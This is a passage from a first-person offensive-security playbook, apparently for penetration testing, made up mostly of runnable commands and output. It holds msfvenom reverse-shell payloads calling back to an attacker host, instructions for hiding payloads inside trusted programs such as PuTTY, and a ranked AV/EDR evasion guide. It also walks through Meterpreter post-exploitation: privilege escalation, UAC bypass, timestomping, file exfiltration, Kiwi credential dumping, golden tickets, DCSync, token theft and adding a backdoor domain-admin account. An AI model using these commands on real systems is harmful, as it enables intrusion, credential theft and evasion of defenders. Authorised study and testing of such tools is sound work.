# Stageless Meterpreter, 64-bit, EXE — one transfer, no second stage
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o shell_stageless.exe

# Meterpreter over HTTPS on 443
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.10.14.5 LPORT=443 -f exe -o shell_https.exe

# Plain shell, 32-bit
msfvenom -a x86 -p windows/shell/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o cmd.exe

# PowerShell one-liner (no file at all — paste it into a shell)
msfvenom -p cmd/windows/reverse_powershell LHOST=10.10.14.5 LPORT=4444 -f raw
# Output is a powershell -e <base64> command. Run it on the target
# and the shell comes back with nothing written to disk.

# HTA file — opens in a browser, runs the payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f hta-psh -o shell.hta

# VBA macro — paste into a Word/Excel document
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f vba -o macro.vba

# ASP page — drop on a Windows web server
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f asp -o shell.asp
```

Linux payloads:

```
# Staged Meterpreter, 64-bit, ELF
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell.elf

# Stageless Meterpreter, 64-bit, ELF
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell_stageless.elf

# Plain shell, 64-bit
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o sh.elf

# Python payload — runs anywhere Python is installed
msfvenom -p python/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.py

# Bash one-liner
msfvenom -p cmd/unix/reverse_bash LHOST=10.10.14.5 LPORT=4444 -f raw
```

Web payloads:

```
# PHP Meterpreter — drop on a PHP server
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.php

# JSP shell — drop on a Java server
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.jsp

# WAR file — deploy through Tomcat manager
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f war -o shell.war

# ASPX shell — drop on an IIS server
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f aspx -o shell.aspx
```

Shellcode output — for pasting into my own loader or exploit:

```
# Raw shellcode
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw -o shellcode.bin

# C array — paste straight into a C loader
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f c

# Python byte string
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f python

# PowerShell byte array
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f psh
```

## 11. msfvenom encoders and bad characters

Encoders transform payload bytes. They exist for two reasons: to remove bad characters that would break the exploit, and to obfuscate the payload from signature detection. The first reason is reliable. The second reason is mostly dead — modern antivirus and EDR detect the decoder stub, not the payload, so an encoded Meterpreter is still a Meterpreter to them. I use encoders for bad characters first, and for evasion only as one layer among several.

```
# List encoders for a platform
msfvenom -l encoders | grep x86
msfvenom -l encoders | grep x64

# The encoders I actually use
x86/shikata_ga_nai    Polymorphic XOR additive feedback encoder.
                      The classic. Still the most reliable x86
                      encoder, 8-25 iterations.
x64/xor_dynamic       XOR encoder for x64 payloads.
x86/countdown         Countdown-based XOR encoder.
x86/fnstenv_mov       FNSTENV-based encoder, avoids null bytes.
cmd/powershell_base64 Base64 for PowerShell payloads.
php/base64            Base64 for PHP payloads.
ruby/base64           Base64 for Ruby payloads.
x64/zutto_dekiru      x64 XOR encoder, alternative to xor_dynamic.
```

```
# Encode with shikata_ga_nai, 8 iterations
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -e x86/shikata_ga_nai -i 8 -f exe -o encoded.exe

# x64 payload with xor_dynamic, 5 iterations
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -e x64/xor_dynamic -i 5 -f exe -o encoded64.exe

# More iterations is not always better. Each iteration grows the
# payload and adds a decoder layer. Past 25 iterations the payload
# gets large and slow, and the decoder stub itself becomes the
# signature. I stop at 8-10 for shikata_ga_nai.
```

Bad characters — bytes that break the exploit when they appear in the payload. The classic list is null byte, newline, carriage return. I find the real list by testing, then tell msfvenom to avoid it.

```
# Avoid null, newline, carriage return
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -b '\x00\x0a\x0d' -f exe -o clean.exe

# Encoder + bad characters together
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -b '\x00\x0a\x0d\x20' -f exe -o clean_enc.exe

# Check the payload size — if the exploit has 400 bytes of space and
# my payload is 600 bytes, it will never work, encoded or not.
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f raw | wc -c
```

How I test whether a payload is detected — before I use it on an engagement:

```
# VirusTotal check through Metasploit (needs a free API key)
msf-virustotal -k <VT_API_KEY> shell.exe

# The result is a count: "12/70 engines flagged it".
# Anything above 0/70 means a defender will see it. My goal is not
# 0/70 with an encoder — that is nearly impossible with a stock
# Meterpreter in 2026. My goal is to know the number before the
# engagement, and to use a different delivery method when it is high.
```

## 12. Template injection and custom payloads (-x, -k)

The `-x` option injects my payload into an existing legitimate executable. The target runs what looks like a normal program, and the payload runs with it. The `-k` option keeps the original program running normally, so the user sees nothing wrong.

```
# Inject Meterpreter into Notepad — it still opens Notepad
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -x notepad.exe -k -f exe -o notepad_patched.exe

# Inject into PuTTY (a tool the target already trusts)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -a x64 --platform windows -x putty.exe -k -f exe -o putty_patched.exe

# The template must match the payload architecture:
#   x86 payload into an x86 binary, x64 payload into an x64 binary.
# Mismatched arch = the binary crashes on launch and the payload
# never runs. Check the binary first:
file putty.exe
# putty.exe: PE32+ executable (console) x86-64, for MS Windows
# PE32+ means x64. PE32 without the + means x86.

# Without -k, the original program does NOT run — the payload runs
# instead and the user sees nothing. That is suspicious. I always
# use -k unless I have a reason not to.
```

Custom templates — build my own carrier instead of using a stock binary:

```
# 1. Compile a small C program that does something plausible
#    (a fake updater, a calculator, a log viewer)
# 2. Use it as the template
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 \
  -x my_updater.exe -k -f exe -o updater_patched.exe

# Why this matters: every antivirus knows the stock Metasploit
# templates (calc.exe, notepad.exe). A custom binary that only I
# have is not in any signature database.
```

Payload size discipline:

```
# Check the size before delivery
ls -lh shell.exe
# A 74 KB Meterpreter EXE is normal. A 400 KB one means something
# went wrong — usually too many encoder iterations.

# Stageless payloads are bigger (the whole Meterpreter is inside).
# Staged payloads are smaller (only the stager is inside).
# When the delivery channel has a size limit (an upload form, a
# macro), staged is the answer. When reliability matters more,
# stageless is the answer.
```

## 13. AV and EDR evasion: what actually works in 2026

Honest truth first: a stock Meterpreter payload is detected by virtually every modern antivirus and EDR on contact. Every blue team has years of signatures for default Metasploit payloads, default listener behaviour, and Meterpreter's network protocol. Encoders do not fix this — the decoder stub is itself a signature. If my plan is "encode it and hope", the plan is wrong.

What actually works, in order of effectiveness:

```
1. Do not drop a file at all.
   Fileless delivery (web_delivery, PowerShell one-liners) leaves
   nothing on disk for a file scanner to find. The payload lives
   only in memory. This is the single most effective evasion step.

2. Use HTTPS transport on port 443.
   reverse_https blends with normal web traffic. reverse_tcp on
   4444 is a beacon that says "Metasploit is here".

3. Use a stageless payload.
   Staged payloads make a second connection to download the stage —
   that second connection is a separate detection event. Stageless
   makes one connection and is done.

4. Use a custom loader, not a stock template.
   Write my own small C or C# loader that decrypts shellcode in
   memory and executes it. The loader is mine, so no signature
   database has it. msfvenom gives me the shellcode (-f raw, -f c);
   the loader is the part that stays undetected.

5. Migrate immediately.
   The exploited process is the most watched process on the box.
   Migrate to explorer.exe or svchost.exe in the first seconds,
   before the EDR finishes its behavioural analysis.

6. Change the defaults.
   Default LPORT 4444, default User-Agent, default certificate —
   all signatured. Change the port, set a custom HTTP user agent
   (HttpUserAgent option on reverse_http/https), and use a custom
   SSL certificate (HandlerSSLCert option).

7. Sleep and jitter.
   A session that calls back instantly and beacons every 5 seconds
   is easy to spot. Set communication timeouts so the session is
   quiet between commands:
   meterpreter > set_timeouts -t 300
   meterpreter > sleep 60
```

```
# Custom HTTPS certificate on the handler — stops the "Metasploit
# default cert" detection
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_https
msf6 exploit(multi/handler) > set LHOST 10.10.14.5
msf6 exploit(multi/handler) > set LPORT 443
msf6 exploit(multi/handler) > set HandlerSSLCert /tmp/my-cert.pem
msf6 exploit(multi/handler) > set HttpUserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
msf6 exploit(multi/handler) > set ExitOnSession false
msf6 exploit(multi/handler) > exploit -j

# Generate the certificate first (self-signed is fine for a lab)
openssl req -x509 -newkey rsa:2048 -keyout my-key.pem -out my-cert.pem \
  -days 365 -nodes -subj "/CN=updates.example.com"
cat my-key.pem my-cert.pem > /tmp/my-cert.pem
```

What does NOT work, despite what old tutorials say:

```
- shikata_ga_nai alone against Windows Defender. It worked in 2015.
  Defender has had a signature for the SGN decoder stub for years.
- Renaming the file to something innocent. The content is scanned,
  not the filename.
- UPX packing a stock payload. UPX-packed Meterpreter is more
  suspicious than unpacked Meterpreter.
- "Just use a different encoder." There are only a handful of
  encoders, and all of them are signatured.
```

## 14. Meterpreter core commands, hands-on walkthrough

Meterpreter is an in-memory post-exploitation payload. It runs as a single thread inside the exploited process, never touches disk, and loads capabilities as extensions at runtime over the channel. This is the prompt I live in after every successful exploit.

```
# The first minute after landing — always the same sequence
meterpreter > sysinfo
Computer     : BLUE
OS           : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture : x64
System Language : en_US
Domain       : WORKGROUP
Logged On Users : 2
Meterpreter  : x64/windows

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > getpid
Current pid: 1234

meterpreter > ps
# Find a stable process to migrate into — explorer.exe for a user
# session, svchost.exe for a SYSTEM session. Never migrate into a
# process that is about to exit.

meterpreter > migrate 5678
[*] Migrating from 1234 to 5678...
[*] Migration completed successfully.

meterpreter > getpid
Current pid: 5678
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
# Same privileges, new process. The session now survives the death
# of the exploited process.
```

Core commands I use in every session:

```
help                    List all commands, grouped by extension
sysinfo                 OS, arch, hostname, domain, Meterpreter type
getuid                  Current user (who am I on this box)
getpid                  Current process ID
ps                      List processes (pid, name, user, path)
kill <pid>              Kill a process by PID
migrate <pid>           Move the session into another process
migrate -N explorer.exe Migrate by process name instead of PID
shell                   Drop to a plain shell on the target
background              Background the session, return to msfconsole
exit                    Close the session
idletime                How long the user has been idle
guid                    Session GUID — identifies this session
machine_id              Unique ID of the target machine
getprivs                List privileges held by the current token
getsystem               Attempt elevation to SYSTEM
hashdump                Dump local SAM hashes (SYSTEM required)
clearev                 Clear the Windows event logs
timestomp               Change file timestamps (anti-forensics)
irb                     Ruby shell inside the Meterpreter session
load <extension>        Load an extension (kiwi, incognito, powershell)
unload <extension>      Unload an extension
run <post-module>       Run a post-exploitation module inline
info <post-module>      Show a post module's options
sleep <seconds>         Pause the session (OPSEC — go quiet)
set_timeouts            Change communication timeouts
transport               List, add, change session transports
```

Privilege check first, escalation second:

```
meterpreter > getprivs

Enabled Process Privileges
==========================

Name
----
SeBackupPrivilege
SeDebugPrivilege
SeImpersonatePrivilege
SeLoadDriverPrivilege
SeRestorePrivilege
SeSecurityPrivilege
SeSystemtimePrivilege
SeTakeOwnershipPrivilege
...
# SeImpersonatePrivilege is the one I look for — it means token
# impersonation will work, and getsystem will probably work too.
# SeDebugPrivilege means I can read other processes' memory.

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory)).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

## 15. Meterpreter filesystem: exfiltration and evidence handling

The filesystem commands are how I collect evidence — and how I get caught if I am careless. Every download is a file leaving the target. I download only what the engagement needs, and I log every file I take.

```
# Navigation
meterpreter > pwd
C:\Windows\system32
meterpreter > ls
meterpreter > ls C:\Users\Administrator\Desktop
meterpreter > cd C:\Users\Administrator\Documents
meterpreter > lcd /tmp/loot
# lcd changes the LOCAL directory — where downloads land on Kali.

# Read files without downloading them
meterpreter > cat C:\Windows\System32\drivers\etc\hosts
meterpreter > cat "C:\Users\Administrator\Desktop\passwords.txt"

# Download — single file, and whole directories
meterpreter > download C:\Users\Administrator\Desktop\secret.docx
[*] Downloading: C:\Users\Administrator\Desktop\secret.docx -> /tmp/loot/secret.docx
meterpreter > download -r C:\Users\Administrator\Documents
# -r downloads recursively. Use it sparingly — a recursive download
# of a user profile is gigabytes and takes forever.

# Upload — tools, scripts, my own binaries
meterpreter > upload /tmp/mimikatz.exe C:\Windows\Temp\mimikatz.exe
meterpreter > upload /tmp/linpeas.sh /tmp/linpeas.sh

# Search the whole drive for what I need
meterpreter > search -f *.txt -d C:\Users
meterpreter > search -f *.kdbx -d C:\
meterpreter > search -f *.pfx -d C:\Users
meterpreter > search -f *password* -d C:\
# search -f takes a glob. It is slow on a full drive — narrow the
# directory first, then widen it.

# Verify what I downloaded — hash it on both ends
meterpreter > checksum md5 C:\Users\Administrator\Desktop\secret.docx
meterpreter > checksum sha1 C:\Users\Administrator\Desktop\secret.docx

# Edit a file in place
meterpreter > edit C:\Windows\Temp\notes.txt

# File operations
meterpreter > mkdir C:\Windows\Temp\work
meterpreter > rmdir C:\Windows\Temp\work
meterpreter > rm C:\Windows\Temp\tool.exe
meterpreter > mv C:\Windows\Temp\a.txt C:\Windows\Temp\b.txt
meterpreter > cp C:\Windows\Temp\a.txt C:\Windows\Temp\b.txt
```

Timestomp — changing timestamps so a dropped file does not stand out:

```
meterpreter > timestomp C:\Windows\Temp\tool.exe -v
# Shows current timestamps (Modified, Accessed, Created, Entry Modified)

meterpreter > timestomp C:\Windows\Temp\tool.exe -b C:\Windows\System32\notepad.exe
# Copies the timestamps from notepad.exe onto my file.
# The file still exists, but it no longer looks freshly created.

# Never timestomp system files. Only my own files, and only to match
# the surrounding directory. A file dated 2009 in a 2026 directory
# is more suspicious than a fresh one.
```

## 16. Meterpreter networking: ipconfig, route, arp, netstat

The network commands tell me where I am inside the target network — and whether there is a second network I can pivot into. I run these on every session before I do anything else, because the pivot decision depends on them.

```
meterpreter > ipconfig

Interface  1
============
Name         : Software Loopback Interface 1
Hardware MAC : 00:00:00:00:00:00
MTU          : 1500
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0

Interface 12
============
Name         : Intel(R) PRO/1000 MT Network Connection
Hardware MAC : 00:0c:29:ab:cd:ef
MTU          : 1500
IPv4 Address : 10.10.10.40
IPv4 Netmask : 255.255.255.0

Interface 14
============
Name         : VMware Virtual Ethernet Adapter
Hardware MAC : 00:50:56:c0:00:01
MTU          : 1500
IPv4 Address : 192.168.56.10
IPv4 Netmask : 255.255.255.0
# TWO interfaces, TWO networks. 10.10.10.0/24 is the network I came
# in on. 192.168.56.0/24 is an internal network I cannot reach from
# Kali. That second interface is a pivot waiting to happen.
```

```
meterpreter > route
IPv4 network routes
====================

Subnet         Netmask          Gateway        Metric  Interface
------         -------          -------        ------  ---------
0.0.0.0        0.0.0.0          10.10.10.1     10      12
10.10.10.0     255.255.255.0    10.10.10.40    276     12
192.168.56.0   255.255.255.0    192.168.56.10  276     14
# The routing table confirms it: a whole second subnet exists
# behind this host. My next move is autoroute (section 22).

meterpreter > arp
ARP cache
=========

IP address       MAC address        Interface
----------       -----------        ---------
10.10.10.1       00:50:56:c0:00:08  12
10.10.10.40      00:0c:29:ab:cd:ef  12
192.168.56.1     00:50:56:c0:00:02  14
192.168.56.20    00:0c:29:12:34:56  14
# ARP entries are live hosts. 192.168.56.20 is a machine on the
# internal network — a pivot target I already know exists.

meterpreter > netstat
Connection list
===============

Proto  Local address          Remote address         State
-----  -------------          --------------         -----
TCP    0.0.0.0:135            0.0.0.0:*              LISTEN
TCP    0.0.0.0:445            0.0.0.0:*              LISTEN
TCP    0.0.0.0:3389           0.0.0.0:*              LISTEN
TCP    10.10.10.40:49159      10.10.14.5:4444        ESTABLISHED
# My session is the ESTABLISHED line. RDP on 3389 is listening —
# if I get credentials, I can come back over RDP without Metasploit.

meterpreter > getproxy
# Shows the proxy settings on the target — useful when the target
# reaches the internet through a proxy and my payload needs to use it.
```

## 17. getsystem and privilege escalation, hands-on

A user-level session is a foothold. SYSTEM is the objective. getsystem tries three techniques in order, and I need to know which one worked — because the technique that works tells me what the target's security configuration allows.

```
meterpreter > getuid
Server username: BLUE\harry
meterpreter > getprivs
# Look for SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege.
# Without one of those, getsystem will probably fail.

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory)).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

# The three techniques, and when each one works:
#   Technique 0 — Named Pipe Impersonation (in service)
#     Creates a service that runs as SYSTEM and impersonates it.
#     Works when I can create services (admin rights).
#   Technique 1 — Named Pipe Impersonation (in memory)
#     Same idea, no service created. The default, and the one that
#     works most often.
#   Technique 2 — Token Duplication
#     Duplicates the token of a SYSTEM process. Works when I can
#     open a SYSTEM process with the right access.

# Force one technique when the default fails:
meterpreter > getsystem -t 0
meterpreter > getsystem -t 1
meterpreter > getsystem -t 2
```

When getsystem fails, the local exploit suggester profiles the host and lists kernel and service exploits that match its patch level:

```
# From msfconsole (background the session first with Ctrl+Z)
msf6 > use post/multi/recon/local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > set SESSION 1
msf6 post(multi/recon/local_exploit_suggester) > set SHOWDESCRIPTION true
msf6 post(multi/recon/local_exploit_suggester) > run

[*] 10.10.10.40 - Collecting local exploits for x64/windows...
[*] 10.10.10.40 - 38 exploit checks are being tried...
[+] 10.10.10.40 - exploit/windows/local/ms16_032_secondary_logon_handle_privesc:
    The target appears to be vulnerable.
[+] 10.10.10.40 - exploit/windows/local/bypassuac_eventvwr:
    The target appears to be vulnerable.
[+] 10.10.10.40 - exploit/windows/local/ms15_051_client_copy_image:
    The target appears to be vulnerable.

# Run the suggester's top hit:
msf6 > use exploit/windows/local/ms16_032_secondary_logon_handle_privesc
msf6 exploit(ms16_032_secondary_logon_handle_privesc) > set SESSION 1
msf6 exploit(ms16_032_secondary_logon_handle_privesc) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms16_032_secondary_logon_handle_privesc) > set LHOST 10.10.14.5
msf6 exploit(ms16_032_secondary_logon_handle_privesc) > set LPORT 4445
msf6 exploit(ms16_032_secondary_logon_handle_privesc) > exploit
[*] Meterpreter session 2 opened
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

# The suggester's output is a SHORTLIST, not a guarantee. Each
# suggested exploit still needs its own check and its own lab test.
# I run them one at a time, highest rank first.
```

UAC bypass — when I am an admin user but not elevated:

```
msf6 > use exploit/windows/local/bypassuac_eventvwr
msf6 exploit(bypassuac_eventvwr) > set SESSION 1
msf6 exploit(bypassuac_eventvwr) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(bypassuac_eventvwr) > set LHOST 10.10.14.5
msf6 exploit(bypassuac_eventvwr) > set LPORT 4445
msf6 exploit(bypassuac_eventvwr) > exploit
# This abuses the Event Viewer auto-elevate behaviour. It only
# works when the user is already in the Administrators group —
# it bypasses the UAC prompt, it does not grant admin rights.
```

## 18. Meterpreter extensions: stdapi, priv, extapi, powershell, python

Extensions are loaded into the session at runtime, over the channel. The base Meterpreter is deliberately small; capabilities arrive just-in-time. That is why a Meterpreter session starts fast and why `load` is one of the first commands I run.

```
# stdapi — loaded by default in every session.
# Filesystem, processes, networking, registry, screenshots,
# keylogging, webcam. Everything in sections 14-16 is stdapi.

# priv — privilege and password database commands.
meterpreter > load priv
meterpreter > getsystem
meterpreter > hashdump
meterpreter > timestomp

# extapi — Windows API extensions: window, service, clipboard,
# ADSI and WMI queries.
meterpreter > load extapi
meterpreter > window_enum
# Lists every open window on the target — what the user is looking
# at right now.

meterpreter > service_enum
# Lists every Windows service and its state. I look for services
# running as SYSTEM with weak permissions — a privilege escalation
# path.

meterpreter > clipboard_get_data
# Reads the target's current clipboard. Passwords get copied and
# pasted more often than anyone admits.

meterpreter > clipboard_monitor_start
meterpreter > clipboard_monitor_dump
# Captures every clipboard change until I stop it.

meterpreter > adsi_computer_enum
meterpreter > adsi_user_enum
meterpreter > adsi_group_enum
# Enumerates the domain through ADSI — computers, users, groups —
# without any extra tooling.

meterpreter > wmi_query "SELECT * FROM Win32_Process"
# Run any WMI query. This is how I enumerate installed software,
# logged-on users and startup programs from inside the session.
```

PowerShell and Python extensions — a full scripting channel inside the session:

```
# PowerShell channel — run PowerShell without powershell.exe
meterpreter > load powershell
meterpreter > powershell_shell
PS > Get-Process
PS > Get-LocalUser
PS > exit

# One-shot PowerShell commands (no interactive shell)
meterpreter > powershell_execute "Get-ChildItem C:\\Users"
meterpreter > powershell_execute "whoami /priv"

# Import a PowerShell script into the session and run it
meterpreter > powershell_import /tmp/Invoke-Mimikatz.ps1
meterpreter > powershell_execute "Invoke-Mimikatz -DumpCreds"

# Python channel — run Python inside the session
meterpreter > load python
meterpreter > python_execute "import os; print(os.listdir('C:\\'))"
meterpreter > python_execute "import socket; print(socket.gethostname())"

# Unload when done — every loaded extension is memory the defender
# can see. I unload extensions I no longer need:
meterpreter > unload kiwi
meterpreter > unload powershell
```

## 19. Kiwi, hands-on: full credential dump walkthrough

Kiwi is the in-process port of Mimikatz, built into Meterpreter as an extension. It dumps credentials from LSASS memory, manages Kerberos tickets, and performs LSA attacks — all without writing Mimikatz to disk. This is the extension I load on every Windows session that reaches SYSTEM, because credentials are the currency of every engagement after the first foothold.

```
# Load it — requires a Meterpreter session, SYSTEM preferred
meterpreter > load kiwi
[*] Loading extension kiwi...
[*] Success.

# Dump everything in memory, parsed and readable
meterpreter > creds_all
# Output format: DOMAIN\username:password or hash
# This is sekurlsa::logonpasswords, parsed. It shows every
# credential LSASS still holds: the current user, any admin who
# logged on recently, service accounts. One line here is often
# the key to the whole domain.

# NTLM hashes only (MSV package)
meterpreter > creds_msv
# Output: username:NTLM hash. These go straight into a
# pass-the-hash attack or into hashcat.

# Kerberos tickets and keys
meterpreter > creds_kerberos
# Shows Kerberos passwords and keys in memory.

# TSPkg (Terminal Services) credentials
meterpreter > creds_tspkg

# WDigest plaintext passwords (when WDigest is enabled)
meterpreter > creds_wdigest

# LiveSSP credentials
meterpreter > creds_livessp

# Windows Credential Manager (saved passwords)
meterpreter > creds_wincred

# DPAPI vault contents
meterpreter > creds_vault
```

SAM and LSA dumps — the hashes that live on disk, not in memory:

```
# SAM database hashes (SYSTEM required)
meterpreter > lsa_dump_sam
# Output: username:RID:LM:NT::: — the same format as hashdump,
# but through the Kiwi LSA interface.

# LSA secrets — service account passwords, cached credentials
meterpreter > lsa_dump_secrets

# Certificates in the machine store
meterpreter > lsa_dump_certs

# Domain cached credentials (DCC2, salted hashes for offline logon)
meterpreter > dcc_dump

# The classic hashdump, for comparison — same data, different path
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
# The aad3b435... value is the empty LM hash. The second value is
# the NT hash. That NT hash is what I crack or pass.
```

Kerberos ticket handling with Kiwi:

```
# List all Kerberos tickets in the session
meterpreter > kerberos_ticket_list

# Dump one ticket in base64
meterpreter > kerberos_ticket_dump 0

# Use a dumped ticket (pass-the-ticket)
meterpreter > kerberos_ticket_use <base64_ticket_data>

# Purge all tickets (clean up after myself, or force re-auth)
meterpreter > kerberos_ticket_purge

# Golden ticket — forge a ticket with the krbtgt hash.
# Needs the krbtgt hash from the domain controller first.
meterpreter > golden_ticket_create -u Administrator -d corp.local \
  -k <krbtgt_ntlm_hash> -s S-1-5-21-1234567890-1234567890-1234567890 \
  -t /tmp/golden.kirbi
# A golden ticket is valid for 10 years by default and grants
# access to anything in the domain. This is the highest-impact
# finding in an AD engagement, and the one I report first.
```

Wi-Fi credentials on the host:

```
meterpreter > wifi_list
meterpreter > wifi_list_shared
# Shows saved Wi-Fi profiles and their plaintext keys.
# A corporate Wi-Fi password is often the same as a domain password.
```

DCSync — pull the whole domain's hashes from the domain controller:

```
# Requires a session on the DC (or with replication rights).
meterpreter > dcsync_ntlm krbtgt
meterpreter > dcsync_ntlm Administrator
# This is the DCSync attack: ask the DC to replicate the account
# to me, the way a real DC would. One command, every hash in the
# domain. I run it once, save the output, and stop — there is no
# reason to run it twice.
```

Kiwi workflow I follow on every Windows host:

```
1. getsystem (if not already SYSTEM)
2. load kiwi
3. creds_all — read every credential in memory
4. creds_msv — collect the NT hashes
5. lsa_dump_sam + lsa_dump_secrets — collect the on-disk secrets
6. Save everything to the database (creds are stored automatically)
7. Use one credential to move laterally — never all of them at once
8. unload kiwi when done
```

## 20. Token impersonation with incognito, hands-on

Incognito steals the access token of another logged-on user and lets my session act as that user — without knowing their password. On a shared workstation or a server where an admin is logged on, this is often faster than cracking any hash.

```
meterpreter > load incognito

# List all tokens on the host
meterpreter > list_tokens -u
Delegation Tokens Available
========================================
CORP\Administrator
CORP\sqlsvc
NT AUTHORITY\SYSTEM

Impersonation Tokens Available
========================================
CORP\Administrator
CORP\jdoe
NT AUTHORITY\LOCAL SERVICE

# -u lists user tokens, -g lists group tokens
meterpreter > list_tokens -g

# Impersonate the domain admin token
meterpreter > impersonate_token CORP\\Administrator
[+] Delegation token available
[+] Successfully impersonated user CORP\Administrator
meterpreter > getuid
Server username: CORP\Administrator
# I am now the domain admin, with no password and no hash.
# Everything I do from here runs as that user.

# Steal a token from a specific process instead
meterpreter > steal_token 1234
# 1234 is the PID of a process running as the user I want.
# Find the PID with ps first.

# Drop back to my own token
meterpreter > rev2self
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

Token attacks beyond impersonation:

```
# Add a user with the stolen token's rights
meterpreter > add_user hacker P@ssw0rd! -h 10.10.10.40

# Add a user to a domain group
meterpreter > add_group_user "Domain Admins" hacker -h 10.10.10.40

# Add a user to a local group
meterpreter > add_localgroup_user Administrators hacker -h 10.10.10.40

# Snarf challenge/response hashes from every token on the box
meterpreter > snarf_hashes
# These are NTLM challenge/response pairs I can crack offline
# with hashcat (mode 5600).
```

Rules for token work:

```
- A delegation token lets me act on the network as that user.
  An impersonation token only works locally. Check which kind I
  stole before I try to use it remotely.
- Tokens die when the user logs off. Work fast, and do not
  background the session for an hour and expect the token to
  still be there.
- rev2self before I finish. Leaving a session impersonating a
  domain admin is how a test turns into an incident.
```

## 21. Post-exploitation modules, hands-on

Post modules run on an existing session. There are around 400 of them, and they automate the enumeration I would otherwise do by hand. I run them from msfconsole with `set SESSION`, or inline from Meterpreter with `run`.

```
# From msfconsole — the standard way
msf6 > use post/windows/gather/enum_applications
msf6 post(windows/gather/enum_applications) > set SESSION 1
msf6 post(windows/gather/enum_applications) > run

# From inside Meterpreter — faster, no context switch
meterpreter > run post/windows/gather/enum_applications
meterpreter > run post/multi/recon/local_exploit_suggester
```

Enumeration modules — know the box before I touch it:

```
# Installed software (what is installed, what version — the patch
# level tells me which local exploits might work)
msf6 > use post/windows/gather/enum_applications
msf6 post(windows/gather/enum_applications) > set SESSION 1
msf6 post(windows/gather/enum_applications) > run

# Shares on the box
msf6 > use post/windows/gather/enum_shares
msf6 post(windows/gather/enum_shares) > set SESSION 1
msf6 post(windows/gather/enum_shares) > run

# Who is logged on right now
msf6 > use post/windows/gather/enum_logged_on_users
msf6 post(windows/gather/enum_logged_on_users) > set SESSION 1
msf6 post(windows/gather/enum_logged_on_users) > run
# Logged-on admins are token targets (section 20) and Kiwi targets
# (section 19). This module tells me who to aim at.

# Installed patches — what is NOT patched is my exploit list
msf6 > use post/windows/gather/enum_patches
msf6 post(windows/gather/enum_patches) > set SESSION 1
msf6 post(windows/gather/enum_patches) > run

# Domain users, computers and groups (from a domain session)
msf6 > use post/windows/gather/enum_ad_users
msf6 post(windows/gather/enum_ad_users) > set SESSION 1
msf6 post(windows/gather/enum_ad_users) > run
msf6 > use post/windows/gather/enum_ad_computers
msf6 post(windows/gather/enum_ad_computers) > set SESSION 1
msf6 post(windows/gather/enum_ad_computers) > run

# Linux enumeration
msf6 > use post/linux/gather/enum_users_history
msf6 post(linux/gather/enum_users_history) > set SESSION 1
msf6 post(linux/gather/enum_users_history) > run
# Reads every user's shell history — credentials and commands
# people typed are in there more often than anyone admits.

msf6 > use post/linux/gather/hashdump
msf6 post(linux/gather/hashdump) > set SESSION 1
msf6 post(linux/gather/hashdump) > run
# Dumps /etc/shadow hashes for offline cracking.
```

Credential gathering modules:

```
# Group Policy Preferences — passwords stored in SYSVOL XML
msf6 > use post/windows/gather/credentials/gpp
msf6 post(windows/gather/credentials/gpp) > set SESSION 1
